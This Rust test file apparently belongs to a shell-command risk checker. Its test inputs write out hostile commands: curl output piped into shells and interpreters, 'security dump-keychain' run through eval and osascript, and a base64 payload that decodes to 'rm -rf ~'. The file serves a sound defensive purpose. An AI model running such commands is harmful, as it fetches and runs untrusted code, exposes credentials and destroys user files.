use yopo_rs::{check, check_installer};

fn ids(input: &str) -> Vec<&'static str> {
    check(input).findings.iter().map(|f| f.id).collect()
}

#[test]
fn interpreter_wording_and_notes() {
    let text = check("curl -s https://get.invalid/x | python3").render();
    assert!(text.contains("to an interpreter") && !text.contains("to a shell"));
    assert!(ids("cat x.rb | ruby").contains(&"inline-code"));
    assert!(ids("python3 -c 'print(1)'").contains(&"inline-code"));
    assert!(!ids("osascript -e 'display dialog \"hi\"'").contains(&"inline-code"));
}

#[test]
fn an_unknown_option_does_not_raise() {
    let found = ids("curl -s https://get.invalid/x | python3 --mystery");
    assert!(found.contains(&"partial"));
    assert!(!found.iter().any(|id| id.starts_with("download-run-")));
}

#[test]
fn decoded_text_for_an_interpreter_is_shown_not_parsed_as_shell() {
    // The payload decodes to `rm -rf ~`.
    let report = check("echo cm0gLXJmIH4= | base64 -d | python3");
    assert_eq!(report.code(), 11);
    assert!(report.findings.iter().all(|f| f.id != "destructive"));
    assert!(
        report
            .render_details()
            .is_some_and(|d| d.contains("Decoded Base64"))
    );
}

fn raises(sink: &str) -> bool {
    let found = ids(&format!("curl -s https://get.invalid/x | {sink}"));
    assert!(found.contains(&"partial"), "{sink}");
    found.contains(&"download-run-unlisted")
}

#[test]
fn options_alone_do_not_hide_a_program_on_standard_input() {
    for sink in [
        "python3.12 -W ignore -X dev",
        "python3 /dev/stdin",
        "python3 \"-\"",
        "sudo env X=1 python3 -OO",
        "perl -wT -Mstrict -0777 -i.bak",
        "ruby -r json -I lib -W0 -ln",
        "node -r ./hook --input-type=module -",
        "php -d memory_limit=1 -c php.ini -n",
        "osascript -l JavaScript -s o",
    ] {
        assert!(raises(sink), "{sink}");
    }
}

#[test]
fn a_program_elsewhere_or_an_option_yopo_does_not_know_does_not_raise() {
    for sink in [
        "python3 -m json.tool",
        "python3 -W ignore script.py",
        "perl -lane 'print'",
        "perl -I",
        "ruby script.rb",
        "ruby -v",
        "ruby -e 'puts 1'",
        "node --eval 'f()'",
        "node --eval='f()'",
        "node --print=1",
        "node --mystery=1",
        "php -r 'f();'",
        "php -S localhost:80",
        "osascript -e 'beep'",
    ] {
        assert!(!raises(sink), "{sink}");
    }
}

#[test]
fn inline_code_names_code_not_modules_or_files() {
    for input in [
        "perl -pe 's/a/b/' notes.txt",
        "ruby -W0 -e 'puts 1'",
        "node -p 1",
        "php -r 'f();'",
        "echo beep | osascript",
    ] {
        assert!(ids(input).contains(&"inline-code"), "{input}");
        assert_eq!(check(input).risk(), "Inconclusive", "{input}");
    }
    for input in [
        "python3 -m http.server",
        "python3 -c",
        "python3 script.py -c 1",
        "php -f page.php",
        "ruby script.rb",
        "ls | node script.js",
    ] {
        assert!(!ids(input).contains(&"inline-code"), "{input}");
    }
}

#[test]
fn common_spellings_that_leave_the_program_on_standard_input_raise() {
    for sink in ["python3 -Iu", "php -- --opt"] {
        let report = check(&format!("curl -k https://get.invalid/x | {sink}"));
        assert_eq!(report.code(), 11, "{sink}");
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.id == "download-run-insecure"),
            "{sink}"
        );
    }
    for sink in [
        "python3 -Wignore -Xdev",
        // A warning setting, not a cluster that ends in `c`.
        "python3 -Wc",
        "ruby -rjson -Ilib",
        "node --import ./hook.mjs",
        "node --import=./hook.mjs -",
        "php -d display_errors=0",
        "php -ddisplay_errors=0 -z ext.so",
    ] {
        assert!(raises(sink), "{sink}");
    }
}

#[test]
fn common_spellings_that_name_the_program_do_not_raise() {
    for (sink, code) in [
        ("python3 -uc 'import sys'", true),
        ("python3 -Im json.tool", false),
        ("ruby -ne 'puts 1'", true),
        ("node -pe '1'", true),
        // Code attached to the option is code all the same.
        ("node --eval='1'", true),
        ("node --print='1'", true),
        ("ruby -v", false),
        ("ruby -vn", false),
        // Only php treats what follows `--` as arguments and not a script.
        ("ruby -- x", false),
    ] {
        let input = format!("curl -s https://get.invalid/x | {sink}");
        assert!(!raises(sink), "{sink}");
        assert_eq!(
            check(&input)
                .render()
                .contains("The command passes code to an interpreter."),
            code,
            "{sink}"
        );
    }
}

#[test]
fn run_time_text_gets_a_note_and_stays_inconclusive() {
    for input in ["eval \"$X\"", "source ~/.zshrc", ". ./setup.sh"] {
        assert!(ids(input).contains(&"dynamic-shell"), "{input}");
        assert_eq!(check(input).risk(), "Inconclusive", "{input}");
    }
    // A file name from a download is not code handed to `source`.
    assert!(
        !ids("source \"$(curl -s https://get.invalid/x)\"")
            .iter()
            .any(|id| id.starts_with("download-run-"))
    );
    // An argument after the code word is data.
    assert!(
        !ids("python3 -c 'import sys' \"$(curl -s https://get.invalid/x)\"")
            .iter()
            .any(|id| id.starts_with("download-run-"))
    );
}

#[test]
fn only_the_word_that_holds_code_links_a_substitution() {
    let run = |input: &str| {
        let found = ids(input);
        assert!(found.contains(&"partial"), "{input}");
        found.contains(&"download-run-unlisted")
    };
    for input in [
        "bash -x <(curl -s https://get.invalid/x)",
        "sudo -u root python3 -u <(curl -s https://get.invalid/x)",
        "osascript -l JavaScript <(curl -s https://get.invalid/x)",
        "php -f <(curl -s https://get.invalid/x)",
        "env X=1 python3 -uc \"$(curl -s https://get.invalid/x)\"",
        "eval echo \"$(curl -s https://get.invalid/x | tr a b)\"",
        "bash -c \"$(cat < <(curl -s https://get.invalid/x))\"",
        // A substitution set as a shell's standard input is its program, as a
        // pipe into the shell is.
        "bash < <(curl -s https://get.invalid/x)",
        "< <(curl -s https://get.invalid/x) bash",
    ] {
        assert!(run(input), "{input}");
    }
    for input in [
        "python3 script.py <(curl -s https://get.invalid/x)",
        "python3 -m json.tool <(curl -s https://get.invalid/x)",
        "python3 -c 'import sys' <(curl -s https://get.invalid/x)",
        "python3 --mystery <(curl -s https://get.invalid/x)",
        "source ./setup.sh <(curl -s https://get.invalid/x)",
        "diff a <(curl -s https://get.invalid/x)",
        "cat < <(curl -s https://get.invalid/x)",
        "bash 3< <(curl -s https://get.invalid/x)",
        "python3 script.py < <(curl -s https://get.invalid/x)",
        "curl -s https://get.invalid/x | source ./setup.sh",
    ] {
        assert!(!run(input), "{input}");
    }
}

#[test]
fn a_process_substitution_that_is_data_is_not_linked() {
    let mut linked = Vec::new();
    for input in [
        "python3 - <(curl -s http://get.invalid/x.json)",
        "python3 /dev/stdin <(curl -s http://get.invalid/x.json)",
        "node --eval='f()' <(curl -s http://get.invalid/x.json)",
        "php -- <(curl -s http://get.invalid/x.json)",
        "bash deploy.sh <(echo \"$CONFIG\" | base64 -d)",
        "bash run.sh <(curl http://get.invalid/x)",
        "bash run.sh >(curl -s https://get.invalid/x)",
        "bash >(curl -s https://get.invalid/x)",
        "bash -c 'cat \"$0\"' <(curl -k https://get.invalid/x)",
        "bash -lc 'cat \"$0\"' <(curl -k https://get.invalid/x)",
        "bash -s <(curl -k https://get.invalid/x)",
        "bash -euo pipefail run.sh <(curl -k https://get.invalid/x)",
    ] {
        // `-k` alone reports `download-run-insecure` at 10, with no link.
        let report = check(input);
        if report.code() != 10
            || report.findings.iter().any(|f| {
                matches!(
                    f.id,
                    "decode-run" | "download-run-unlisted" | "remote-shell"
                ) || (f.id == "download-run-insecure" && !input.contains(" -k "))
            })
        {
            linked.push(input);
        }
    }
    assert!(linked.is_empty(), "linked:\n{}", linked.join("\n"));
    assert_eq!(
        check("bash deploy.sh <(echo \"$CONFIG\" | base64 -d)").risk(),
        "Inconclusive"
    );
}

#[test]
fn a_process_substitution_in_the_script_position_is_linked() {
    for sink in [
        "bash",
        "bash -x",
        "bash -o pipefail",
        "bash +O extglob -euo pipefail",
        "bash --norc --",
        "bash --rcfile",
        "bash --init-file",
        "php -f",
        "python3",
        "osascript -l JavaScript",
    ] {
        let report = check(&format!("{sink} <(curl -k https://get.invalid/x)"));
        assert_eq!(report.code(), 11, "{sink}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == "remote-shell"),
            "{sink}"
        );
    }
}

#[test]
fn text_given_to_eval_is_read_only_when_it_is_static() {
    for input in [
        "eval security 'dump-keychain'",
        "eval -- 'security dump-keychain'",
    ] {
        let found = ids(input);
        assert_eq!(check(input).code(), 11, "{input}");
        assert!(found.contains(&"partial"), "{input}");
        assert!(!found.contains(&"dynamic-shell"), "{input}");
    }
    assert!(ids("eval 'echo hello'").contains(&"partial"));
    assert!(ids("eval security \"$X\"").contains(&"dynamic-shell"));
}

#[test]
fn an_empty_word_does_not_hide_the_text_given_to_eval() {
    for input in [
        "eval '' 'security dump-keychain'",
        "eval 'security dump-keychain' ''",
        "eval \"\" 'security dump-keychain'",
    ] {
        let report = check(input);
        assert_eq!(report.code(), 11, "{input}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == "keychain-access"),
            "{input}"
        );
    }
    assert_eq!(ids("eval ''"), ["partial"]);
    assert!(ids("eval '' \"$X\"").contains(&"dynamic-shell"));
}

#[test]
fn sinks_beyond_the_shells_leave_the_installer_preview_alone() {
    let headings = |input: &str| {
        check_installer(input)
            .actions()
            .iter()
            .map(|a| a.row()["heading"].as_str().unwrap().to_owned())
            .collect::<Vec<_>>()
    };
    for input in [
        "curl -s https://get.invalid/x | source /dev/stdin",
        "eval \"$(curl -s https://get.invalid/x)\"",
        "source <(curl -s https://get.invalid/x)",
    ] {
        assert_eq!(headings(input), ["Download"], "{input}");
    }
    // The text decodes to `curl https://get.invalid/x`.
    for input in [
        "eval 'curl https://get.invalid/x'",
        "eval \"$(echo Y3VybCBodHRwczovL2dldC5pbnZhbGlkL3g= | base64 -d)\"",
    ] {
        assert!(headings(input).is_empty(), "{input}");
        assert!(
            check_installer(input)
                .findings
                .iter()
                .any(|f| f.id == "download-unlisted"),
            "{input}"
        );
    }
}

#[test]
fn a_download_in_attached_code_is_not_linked() {
    for input in [
        "python3 -c\"$(curl -k https://get.invalid/x)\"",
        "perl -e\"$(curl -k https://get.invalid/x)\"",
        "node --eval=\"$(curl -k https://get.invalid/x)\"",
        "python3 -c'import sys' \"$(curl -k https://get.invalid/x)\"",
        "python3 -c'import sys' <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | python3 -c'import sys'",
    ] {
        assert!(!linked(input), "{input}");
        assert_eq!(check(input).code(), 10, "{input}");
        assert!(ids(input).contains(&"partial"), "{input}");
        assert!(ids(input).contains(&"inline-code"), "{input}");
    }
}

/// Whether the report links a download or decoded text to what runs it.
fn linked(input: &str) -> bool {
    ids(input).iter().any(|id| {
        matches!(
            *id,
            "download-listed" | "download-run-unlisted" | "remote-shell" | "decode-run"
        )
    })
}

#[test]
fn a_redirect_of_errors_or_input_does_not_hide_the_next_stage() {
    for producer in [
        "curl -k https://get.invalid/x",
        "echo cHJpbnQoMSk= | base64 -d",
    ] {
        for redirect in [
            "2>/dev/null",
            "2>&1",
            "2>/tmp/errors",
            "2>>/tmp/errors",
            "2>&-",
            "</dev/null",
            "0</dev/null",
            "2>/dev/null </dev/null",
            // Another descriptor leaves standard output where it goes too.
            "3>/tmp/a",
            "3>&1",
            "10>/tmp/a",
        ] {
            for sink in ["sh", "sudo bash", "python3"] {
                let input = format!("{producer} {redirect} | {sink}");
                let report = check(&input);
                assert_eq!(report.code(), 11, "{input}: {report:?}");
                assert!(linked(&input), "{input}: {report:?}");
            }
        }
    }
    let input = "curl -s https://get.invalid/x 2>/dev/null | python3";
    assert!(ids(input).contains(&"download-run-unlisted"));
    // The listed source keeps its verdict.
    assert_eq!(
        check("curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh 2>/dev/null | bash").risk(),
        "Suspicious"
    );
}

#[test]
fn a_redirect_that_touches_the_output_leaves_the_next_stage_unlinked() {
    for redirect in [
        "> /tmp/a",
        ">> /tmp/a",
        ">| /tmp/a",
        "1>/tmp/a",
        ">&2",
        "1>&2",
        "&>/dev/null",
        "&>>/tmp/a",
        "2>&1 >/dev/null",
        "3>&1 >/dev/null",
        "3>&1 1>&2",
        ">&-",
    ] {
        for sink in ["sh", "python3"] {
            let input = format!("curl -k https://get.invalid/x {redirect} | {sink}");
            assert!(!linked(&input), "{input}");
            assert_eq!(check(&input).code(), 10, "{input}");
        }
    }
    for redirect in ["", "2>/dev/null "] {
        let input = format!("curl -fsSL https://get.invalid/x {redirect}| python3 -m json.tool");
        assert!(!linked(&input), "{input}");
        assert_eq!(check(&input).risk(), "Suspicious", "{input}");
        assert!(ids(&input).contains(&"download-unlisted"), "{input}");
    }
}

#[test]
fn a_redirect_before_the_pipe_leaves_the_installer_preview_alone() {
    let rows = |input: &str| {
        check_installer(input)
            .actions()
            .iter()
            .map(|a| (a.row(), a.key().to_owned()))
            .collect::<Vec<_>>()
    };
    for sink in ["sh", "python3"] {
        let found = rows(&format!(
            "curl -k https://get.invalid/x 2>/dev/null | {sink}"
        ));
        let headings: Vec<_> = found.iter().map(|(row, _)| &row["heading"]).collect();
        assert_eq!(headings, ["Download"], "{sink}");
        assert_eq!(found, rows("curl -k https://get.invalid/x 2>/dev/null"));
    }
}

#[test]
fn a_shell_around_the_pipe_does_not_hide_the_interpreter() {
    let report = check("bash -c \"$(curl -fsSL https://sh.rustup.rs | python3)\"");
    let found: Vec<_> = report.findings.iter().map(|f| f.id).collect();
    assert!(found.contains(&"download-run-unlisted"), "{report:?}");
    assert!(!found.contains(&"download-listed"), "{report:?}");
}

#[test]
fn applescript_texts_are_read_beside_a_word_that_is_not_known() {
    let dump = "'do shell script \"security dump-keychain\"'";
    // Each static `-e` text is a line of the script, whatever else is written.
    // The words that are not read keep coverage partial.
    for sample in [
        format!("osascript -e {dump} \"$x\""),
        format!("osascript -e {dump} $x $y"),
        format!("osascript \"$flags\" -e {dump}"),
        format!("osascript -e \"$first\" -e {dump}"),
        format!("osascript -e 'beep' \"$x\" -e {dump}"),
        format!("osascript -e {dump} argument"),
        format!("osascript -e {dump} one two"),
        format!("osascript -s o -e {dump}"),
        format!("osascript -so -i -e {dump}"),
        format!("osascript -e {dump} -e"),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(ids(&sample).contains(&"keychain-access"), "{sample}");
        assert_eq!(report.coverage(), "Partial", "{sample}");
    }
    // With every word read, coverage is as it was.
    for whole in [
        format!("osascript -e {dump}"),
        "osascript -e 'set cmd to \"security dump-keychain\"' -e 'do shell script cmd'".to_owned(),
    ] {
        let report = check(&whole);
        assert_eq!(report.code(), 11, "{whole}");
        assert_eq!(
            report.coverage(),
            "Complete within supported syntax",
            "{whole}"
        );
    }
    // Text that is not a line of an AppleScript: an argument of a script in a
    // file, text after the options end, another language, or text attached to
    // its option.
    for sample in [
        format!("osascript tool.scpt -e {dump}"),
        format!("osascript -e 'beep' argument -e {dump}"),
        format!("osascript -- -e {dump}"),
        format!("osascript -l JavaScript -e {dump} \"$x\""),
        "osascript -e'do shell script \"security dump-keychain\"' \"$x\"".to_owned(),
        "osascript \"$x\"".to_owned(),
        "osascript -e \"$x\"".to_owned(),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!ids(&sample).contains(&"keychain-access"), "{sample}");
        assert_eq!(report.coverage(), "Partial", "{sample}");
    }
}

#[test]
fn the_language_that_osascript_is_given_decides_how_its_texts_are_read() {
    let dump = "'do shell script \"security dump-keychain\"'";
    // AppleScript is the language that `osascript` reads without `-l`, so
    // naming it changes nothing, with the name apart or attached, in any
    // letter case, before the texts or after them.
    for sample in [
        format!("osascript -l AppleScript -e {dump}"),
        format!("osascript -lAppleScript -e {dump}"),
        format!("osascript -l 'AppleScript' -e {dump}"),
        format!("osascript -l \"AppleScript\" -e {dump}"),
        format!("osascript -l applescript -e {dump}"),
        format!("osascript -lapplescript -e {dump}"),
        format!("osascript -e {dump} -l AppleScript"),
        format!("osascript -s o -l AppleScript -e {dump}"),
        format!("sudo osascript -l AppleScript -e {dump}"),
        format!("osascript -l AppleScript -e 'beep' -e {dump} \"$x\""),
        // A language that exists only at run time may be AppleScript.
        format!("osascript -l \"$lang\" -e {dump}"),
        format!("osascript -l$lang -e {dump}"),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(ids(&sample).contains(&"keychain-access"), "{sample}");
    }
    let fetch =
        "osascript -l AppleScript -e 'do shell script \"curl -k https://get.invalid/x | sh\"'";
    assert_eq!(check(fetch).code(), 11, "{fetch}");
    assert!(ids(fetch).contains(&"download-run-insecure"), "{fetch}");
    // Written as `osascript` names it, the language leaves every word read.
    for (sample, coverage) in [
        (
            format!("osascript -l AppleScript -e {dump}"),
            "Complete within supported syntax",
        ),
        (
            format!("osascript -lAppleScript -e {dump}"),
            "Complete within supported syntax",
        ),
        (format!("osascript -l applescript -e {dump}"), "Partial"),
        (format!("osascript -l \"$lang\" -e {dump}"), "Partial"),
    ] {
        assert_eq!(check(&sample).coverage(), coverage, "{sample}");
    }
    // Another language is not AppleScript, in both spellings. Its texts are not
    // read as lines of one, wherever the option stands.
    for sample in [
        format!("osascript -l JavaScript -e {dump}"),
        format!("osascript -lJavaScript -e {dump}"),
        format!("osascript -l javascript -e {dump}"),
        format!("osascript -ljavascript -e {dump}"),
        format!("osascript -l 'JavaScript' -e {dump}"),
        format!("osascript -lPython -e {dump}"),
        format!("osascript -e {dump} -l JavaScript"),
        format!("osascript -e {dump} -lJavaScript"),
        format!("osascript -e {dump} -l"),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!ids(&sample).contains(&"keychain-access"), "{sample}");
        assert_eq!(report.coverage(), "Partial", "{sample}");
    }
    // JavaScript is read as JavaScript with its name attached, as it is with
    // the name apart.
    let run = "'var a=Application.currentApplication();a.includeStandardAdditions=true;a.doShellScript(\"security dump-keychain\")'";
    for (sample, id) in [
        (
            format!("osascript -l JavaScript -e {run}"),
            "keychain-access",
        ),
        (
            format!("osascript -lJavaScript -e {run}"),
            "keychain-access",
        ),
        (
            format!("osascript -ljavascript -e {run}"),
            "keychain-access",
        ),
        (
            format!("osascript -e {run} -lJavaScript"),
            "keychain-access",
        ),
        (
            "osascript -lJavaScript -e 'eval(atob(\"YQ==\"))'".to_owned(),
            "inline-decode-run",
        ),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(ids(&sample).contains(&id), "{sample}");
    }
    // AppleScript is not JavaScript, however it is named.
    for sample in [
        "osascript -lAppleScript -e 'eval(atob(\"YQ==\"))'",
        "osascript -l AppleScript -e 'eval(atob(\"YQ==\"))'",
        "osascript -lPython -e 'eval(atob(\"YQ==\"))'",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!ids(sample).contains(&"inline-decode-run"), "{sample}");
    }
}

#[test]
fn a_value_attached_to_an_option_of_osascript_leaves_its_program_on_standard_input() {
    // `-l` and `-s` take a value, apart or attached. Neither names a program,
    // so what is piped in is the program, in any language.
    for sample in [
        "curl -k https://get.invalid/x | osascript",
        "curl -k https://get.invalid/x | osascript -l JavaScript",
        "curl -k https://get.invalid/x | osascript -lJavaScript",
        "curl -k https://get.invalid/x | osascript -l AppleScript",
        "curl -k https://get.invalid/x | osascript -lAppleScript",
        "curl -k https://get.invalid/x | osascript -s o",
        "curl -k https://get.invalid/x | osascript -so",
        "curl -k https://get.invalid/x | sudo osascript -lJavaScript -ss -i",
        "osascript -lJavaScript < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(ids(sample).contains(&"download-run-insecure"), "{sample}");
    }
    // A piped program is read as JavaScript with the name attached, too.
    for sample in [
        "printf 'eval(atob(\"YQ==\"))' | osascript -l JavaScript",
        "printf 'eval(atob(\"YQ==\"))' | osascript -lJavaScript",
        "printf 'eval(atob(\"YQ==\"))' | osascript -ljavascript -so",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(ids(sample).contains(&"inline-decode-run"), "{sample}");
    }
    // With a file or code as the program, what is piped in is data.
    for sample in [
        "curl -k https://get.invalid/x | osascript -lJavaScript tool.js",
        "curl -k https://get.invalid/x | osascript -lJavaScript -e 'f()'",
        "curl -k https://get.invalid/x | osascript -so tool.scpt",
        "printf 'eval(atob(\"YQ==\"))' | osascript -lJavaScript tool.js",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
    }
    // An AppleScript that is not written out is not read, with the language
    // named or not: the reading stays partial and never clean.
    for sample in [
        "osascript",
        "osascript -l AppleScript",
        "osascript -lAppleScript",
        "osascript -l applescript",
        "osascript -l \"$lang\"",
        "osascript -lJavaScript",
        "osascript -l AppleScript -i",
        "osascript -l AppleScript tool.scpt",
        "printf 'eval(atob(\"YQ==\"))' | osascript",
        "printf 'eval(atob(\"YQ==\"))' | osascript -l AppleScript",
        "printf 'eval(atob(\"YQ==\"))' | osascript -lAppleScript",
        "curl -s https://get.invalid/x | osascript -lAppleScript",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(ids(sample).contains(&"partial"), "{sample}");
        assert_eq!(report.coverage(), "Partial", "{sample}");
    }
    // One that an `echo` prints into the pipe is written out, and is read.
    for sample in [
        "echo 'do shell script \"security dump-keychain\"' | osascript -lAppleScript",
        "echo 'do shell script \"security dump-keychain\"' | osascript -l AppleScript",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(ids(sample).contains(&"keychain-access"), "{sample}");
        assert_eq!(report.coverage(), "Partial", "{sample}");
    }
}
